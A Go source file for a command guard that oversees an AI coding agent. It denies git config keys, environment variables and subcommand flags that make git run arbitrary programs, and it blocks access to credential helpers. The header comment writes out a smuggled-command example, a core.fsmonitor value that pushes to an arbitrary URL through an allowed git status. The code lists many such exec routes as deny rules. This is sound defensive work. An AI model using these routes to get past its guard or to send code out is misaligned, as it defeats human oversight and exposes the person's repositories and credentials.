package guard

import (
	"slices"
	"strings"
)

// Programs git runs (docs/design/guard.md, As built: push to the
// origin). git runs a program a configuration key, a variable or an
// option names (core.fsmonitor, core.pager, GIT_EDITOR, rebase --exec),
// and the guard does not read that program: `git -c core.fsmonitor="git
// push URL HEAD" status` would push anywhere through an allowed git
// status. So, whatever the policy says, the guard denies setting such a
// key with git -c, --config-env or git config, setting such a variable
// in front of a command or exporting it, and the subcommands and
// options that run a command they are given. What git runs from a
// configuration already in place before the session is the person's,
// as ~/.gitconfig is.

// gitProgramRule is the built-in rule of a key or variable that names a
// program git runs.
var gitProgramRule = Rule{Fix: "set no git configuration or variable that names a program git runs (an editor, a pager, hooks, fsmonitor, ssh, a diff, merge or filter driver, a credential helper): run the program as a command of its own. For no pager use git --no-pager (or -P), or git -c core.pager=cat for one command (git config of it is refused); for no editor set GIT_EDITOR=true or core.editor=true, or use git commit --no-edit, then git rebase --continue"}

// gitConfigVarRule is the built-in rule of the variables that carry git
// configuration or name a file of it, which could set any key: the
// identity's, a program's or a remote's.
var gitConfigVarRule = Rule{Fix: "the git identity is the session's, and git configuration in a variable could also name a program git runs or another remote: set no GIT_CONFIG_* variable, and use the session's configuration as it is"}

// gitCredentialRule is the built-in rule of git credential and its
// helpers, which print the person's forge credentials.
var gitCredentialRule = Rule{Fix: "the forge's credentials are the person's: do not read or change them; git push and gh use them without printing"}

// inertProgram reports whether a value of an editor's or a pager's key
// or variable runs nothing that does anything: true, :, cat, and false
// (for pager.CMD, which takes a boolean too).
func inertProgram(v string) bool {
	switch strings.TrimSpace(v) {
	case "true", ":", "cat", "false":
		return true
	}
	return false
}

// inertKey reports whether a key is an editor's or a pager's, whose
// inert values (inertProgram) are allowed.
func inertKey(k string) bool {
	k = strings.ToLower(k)
	return k == "core.editor" || k == "sequence.editor" || k == "core.pager" || strings.HasPrefix(k, "pager.")
}

// inertVars are the variables of an editor or a pager, whose inert
// values are allowed.
var inertVars = []string{"GIT_EDITOR", "GIT_SEQUENCE_EDITOR", "GIT_PAGER", "EDITOR", "VISUAL", "PAGER"}

// gitMaintenanceFix is the fix of git maintenance's commands that
// change the user's configuration and schedule.
const gitMaintenanceFix = "git maintenance changes the user's git configuration and schedules background runs: leave it to the person; git maintenance run, once, is allowed"

// gitRunsFix is the fix of the subcommands and options that run a
// command they are given.
const gitRunsFix = "git would run a command the guard does not read: run that command as one of its own"

// builtinRuns are the built-in rules of git subcommands and options that
// run a command they are given, or run programs from a template or a
// configuration they set. They are not copied into Claude Code's rules
// (Coarse): the guard reads each, and the copy is the coarse one.
var builtinRuns = []Rule{
	{Words: []string{"git", "rebase"}, Flags: []string{"-x", "--exec"}, Fix: gitRunsFix},
	{Words: []string{"git", "submodule", "foreach"}, Fix: gitRunsFix},
	{Words: []string{"git", "bisect", "run"}, Fix: gitRunsFix},
	{Words: []string{"git", "difftool"}, Flags: []string{"-x", "--extcmd"}, Fix: gitRunsFix},
	{Words: []string{"git", "filter-branch"}, Fix: gitRunsFix},
	{Words: []string{"git", "grep"}, Flags: []string{"-O", "--open-files-in-pager"}, Fix: gitRunsFix},
	{Words: []string{"git", "fetch"}, Flags: []string{"--upload-pack"}, Fix: gitRunsFix},
	{Words: []string{"git", "pull"}, Flags: []string{"--upload-pack"}, Fix: gitRunsFix},
	{Words: []string{"git", "ls-remote"}, Flags: []string{"--upload-pack", "--exec"}, Fix: gitRunsFix},
	{Words: []string{"git", "archive"}, Flags: []string{"--exec"}, Fix: gitRunsFix},
	{Words: []string{"git", "clone"}, Flags: []string{"-u", "--upload-pack", "-c", "--config", "--template"}, Fix: gitRunsFix},
	{Words: []string{"git", "init"}, Flags: []string{"--template"}, Fix: gitRunsFix},
	{Words: []string{"git", "send-email"}, Fix: gitRunsFix},
	{Words: []string{"git", "instaweb"}, Fix: gitRunsFix},
	// git maintenance writes the user's configuration ([maintenance]
	// repo=) and schedules runs with the system's scheduler.
	{Words: []string{"git", "maintenance", "register"}, Fix: gitMaintenanceFix},
	{Words: []string{"git", "maintenance", "unregister"}, Fix: gitMaintenanceFix},
	{Words: []string{"git", "maintenance", "start"}, Fix: gitMaintenanceFix},
	{Words: []string{"git", "maintenance", "stop"}, Fix: gitMaintenanceFix},
	{Words: []string{"git", "credential"}, Fix: gitCredentialRule.Fix},
	{Words: []string{"git", "credential-store"}, Fix: gitCredentialRule.Fix},
	{Words: []string{"git", "credential-cache"}, Fix: gitCredentialRule.Fix},
}

// gitProgramKey reports whether a git config key, in any case, names a
// program git runs, or a template, hooks or a protocol that runs one.
func gitProgramKey(k string) bool {
	k = strings.ToLower(k)
	switch k {
	case "core.fsmonitor", "core.pager", "core.editor", "sequence.editor", "core.hookspath", "core.sshcommand",
		"core.gitproxy", "core.askpass", "core.alternaterefscommand", "diff.external", "credential.helper",
		"interactive.difffilter", "uploadpack.packobjectshook", "init.templatedir", "gpg.program", "ssh.variant":
		return true
	}
	for _, p := range [...]string{"pager.", "filter.", "difftool.", "mergetool.", "protocol.", "sendemail.", "browser.", "man.", "gpg.", "hook."} {
		if strings.HasPrefix(k, p) {
			return true
		}
	}
	section, rest, ok := strings.Cut(k, ".")
	if !ok {
		return false
	}
	i := strings.LastIndexByte(rest, '.')
	if i < 0 {
		return false
	}
	switch name := rest[i+1:]; section {
	case "diff":
		return name == "command" || name == "textconv"
	case "merge":
		return name == "driver"
	case "credential":
		return name == "helper"
	case "remote":
		return name == "uploadpack" || name == "receivepack" || name == "vcs"
	case "submodule":
		return name == "update" // !COMMAND runs it
	}
	return false
}

// gitProgramSection reports whether a section's name, renamed to or
// from, could hold a key gitProgramKey names.
func gitProgramSection(s string) bool {
	s, _, _ = strings.Cut(strings.ToLower(s), ".")
	return slices.Contains([]string{"core", "sequence", "diff", "credential", "interactive", "uploadpack", "init", "gpg", "ssh",
		"pager", "filter", "difftool", "mergetool", "protocol", "sendemail", "browser", "man", "merge", "remote", "hook", "submodule"}, s)
}

// gitProgramVars are the variables that name a program git, or the
// programs it starts, run.
var gitProgramVars = []string{"GIT_EDITOR", "GIT_SEQUENCE_EDITOR", "GIT_PAGER", "GIT_SSH", "GIT_SSH_COMMAND",
	"GIT_PROXY_COMMAND", "GIT_EXTERNAL_DIFF", "GIT_ASKPASS", "SSH_ASKPASS", "GIT_EXEC_PATH", "GIT_TEMPLATE_DIR",
	"GIT_ALLOW_PROTOCOL", "EDITOR", "VISUAL", "PAGER"}

// gitProgram denies setting a variable gitProgramVars names to value,
// unless an editor's or a pager's is set to an inert one
// (inertProgram), and reports whether it denied. value is nil where the
// value is not known or not given (export NAME).
func (ch *checker) gitProgram(name string, value *Word) bool {
	name = strings.TrimSuffix(name, "+")
	if !slices.Contains(gitProgramVars, name) {
		return false
	}
	if value != nil && value.Known && slices.Contains(inertVars, name) && inertProgram(value.Text) {
		return false
	}
	ch.deny(denial(ch.p, gitProgramRule, "setting `"+name+"`", false))
	return true
}

// gitPrograms checks a git command's -c and --config-env before its
// subcommand, and git config's writes, for a key that names a program.
func (ch *checker) gitPrograms(args []Word, tail bool) {
	for i := 0; i < len(args); i++ {
		a := args[i]
		if !a.Known || !strings.HasPrefix(a.Text, "-") {
			break
		}
		name, value, eq := strings.Cut(a.Text, "=")
		v := Word{Text: value, Known: true}
		switch {
		case name == "--exec-path" && eq:
			// git runs its programs, git-remote-https among them, from
			// there, whatever the subcommand.
			ch.deny(denial(ch.p, gitProgramRule, "git --exec-path=DIR", false))
			return
		case !eq && slices.Contains(gitGlobalValue, a.Text):
			if i+1 >= len(args) {
				return
			}
			i++
			v = args[i]
		case !eq:
			continue
		}
		if name != "-c" && name != "--config-env" {
			continue
		}
		k, val, _ := strings.Cut(v.Text, "=")
		// An editor or a pager set to an inert value with -c runs
		// nothing; --config-env's value is a variable's, not known.
		if name == "-c" && v.Known && inertKey(k) && inertProgram(val) {
			continue
		}
		if !v.Known || gitProgramKey(k) {
			ch.deny(denial(ch.p, gitProgramRule, "git -c or --config-env of a key that names a program", !v.Known))
			return
		}
	}
	m, rest := ch.matchWords("git", []string{"config"}, args, tail)
	if m == matched {
		m = configWriteFunc(gitProgramKey, gitProgramSection, rest, tail)
	}
	if m != noMatch {
		ch.deny(denial(ch.p, gitProgramRule, "git config of a key that names a program", m == unsure))
	}
}
